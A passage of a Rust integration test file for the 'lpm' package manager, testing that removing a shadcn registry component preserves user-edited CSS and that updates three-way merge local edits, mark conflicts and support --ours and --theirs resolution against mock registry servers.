        .read_file("src/app/globals.css")
        .replace("0.2s ease-out", "0.35s cubic-bezier(0.2, 0, 0, 1)");
    project.write_file("src/app/globals.css", &customized_css);

    let remove_out = lpm(&project)
        .args(["remove", "@kit/accordion"])
        .output()
        .unwrap();
    assert!(
        remove_out.status.success(),
        "remove failed: {}",
        String::from_utf8_lossy(&remove_out.stderr)
    );
    assert_eq!(
        project.read_file("src/app/globals.css"),
        customized_css,
        "user-edited CSS block must be preserved on remove"
    );
}

#[tokio::test]
async fn shadcn_update_three_way_merges_clean_edits_marks_conflicts_and_supports_ours_theirs() {
    let server_v1 = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/card.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "$schema": "https://ui.shadcn.com/schema/registry-item.json",
            "name": "card",
            "type": "registry:ui",
            "files": [{
                "path": "registry/new-york-v4/ui/card.tsx",
                "type": "registry:ui",
                "content": "export const HEADER = 'v1';\nexport const BODY = 'v1';\nexport const FOOTER = 'v1';\n"
            }]
        })))
        .mount(&server_v1)
        .await;

    let server_v2 = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/card.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "$schema": "https://ui.shadcn.com/schema/registry-item.json",
            "name": "card",
            "type": "registry:ui",
            "files": [{
                "path": "registry/new-york-v4/ui/card.tsx",
                "type": "registry:ui",
                "content": "export const HEADER = 'v1';\nexport const BODY = 'v1';\nexport const FOOTER = 'v2-upstream';\n"
            }]
        })))
        .mount(&server_v2)
        .await;

    let project = TempProject::empty(r#"{"name":"shadcn-merge-app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({ "@kit": format!("{}/r/{{name}}.json", server_v1.uri()) }),
    );

    // Install v1 and cache the clean upstream base.
    lpm(&project)
        .args([
            "add",
            "@kit/card",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();

    // Local non-overlapping edit on HEADER, upstream v2 changes FOOTER.
    project.write_file(
        "src/components/ui/card.tsx",
        "export const HEADER = 'local-custom';\nexport const BODY = 'v1';\nexport const FOOTER = 'v1';\n",
    );
    write_shadcn_project_configs(
        &project,
        json!({ "@kit": format!("{}/r/{{name}}.json", server_v2.uri()) }),
    );

    // 1. Bare `lpm add --update` discovers `@kit/card` and performs a clean 3-way merge.
    let clean_out = lpm(&project)
        .args([
            "add",
            "--update",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(
        clean_out.status.success(),
        "clean shadcn --update failed:\nstdout: {}\nstderr: {}",
        String::from_utf8_lossy(&clean_out.stdout),
        String::from_utf8_lossy(&clean_out.stderr)
    );
    let merged = project.read_file("src/components/ui/card.tsx");
    assert_eq!(
        merged,
        "export const HEADER = 'local-custom';\nexport const BODY = 'v1';\nexport const FOOTER = 'v2-upstream';\n"
    );

    // 2. Overlapping edit on FOOTER with a v3 upstream edit produces conflict markers and exits 1.
    let server_v3 = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/card.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "$schema": "https://ui.shadcn.com/schema/registry-item.json",
            "name": "card",
            "type": "registry:ui",
            "files": [{
                "path": "registry/new-york-v4/ui/card.tsx",
                "type": "registry:ui",
                "content": "export const HEADER = 'v1';\nexport const BODY = 'v1';\nexport const FOOTER = 'v3-upstream';\n"
            }]
        })))
        .mount(&server_v3)
        .await;
    project.write_file(
        "src/components/ui/card.tsx",
        "export const HEADER = 'local-custom';\nexport const BODY = 'v1';\nexport const FOOTER = 'local-footer';\n",
    );
    write_shadcn_project_configs(
        &project,
        json!({ "@kit": format!("{}/r/{{name}}.json", server_v3.uri()) }),
    );

    let conflict_out = lpm(&project)
        .args([
            "add",
            "@kit/card",
            "--update",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(
        !conflict_out.status.success(),
        "overlapping conflict must exit non-zero"
    );
    let conflicted = project.read_file("src/components/ui/card.tsx");
    assert!(conflicted.contains("<<<<<<< ours"), "{conflicted}");
    assert!(conflicted.contains(">>>>>>> theirs"), "{conflicted}");

    // 3. `--update --ours` keeps local content (advancing base to v3);
    //    then a v4 upstream conflict resolved with `--update --theirs` takes upstream v4
    //    while preserving the non-overlapping local HEADER edit.
    project.write_file(
        "src/components/ui/card.tsx",
        "export const HEADER = 'local-custom';\nexport const BODY = 'v1';\nexport const FOOTER = 'local-footer';\n",
    );
    lpm(&project)
        .args([
            "add",
            "@kit/card",
            "--update",
            "--ours",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(
        project
            .read_file("src/components/ui/card.tsx")
            .contains("FOOTER = 'local-footer'")
    );

    let server_v4 = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/card.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "$schema": "https://ui.shadcn.com/schema/registry-item.json",
            "name": "card",
            "type": "registry:ui",
            "files": [{
                "path": "registry/new-york-v4/ui/card.tsx",
                "type": "registry:ui",
                "content": "export const HEADER = 'v1';\nexport const BODY = 'v1';\nexport const FOOTER = 'v4-upstream';\n"
            }]
        })))
        .mount(&server_v4)
        .await;
    write_shadcn_project_configs(
        &project,
        json!({ "@kit": format!("{}/r/{{name}}.json", server_v4.uri()) }),
    );
    lpm(&project)
        .args([
            "add",
            "@kit/card",
            "--update",
            "--theirs",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert_eq!(
        project.read_file("src/components/ui/card.tsx"),
        "export const HEADER = 'local-custom';\nexport const BODY = 'v1';\nexport const FOOTER = 'v4-upstream';\n"
    );
}
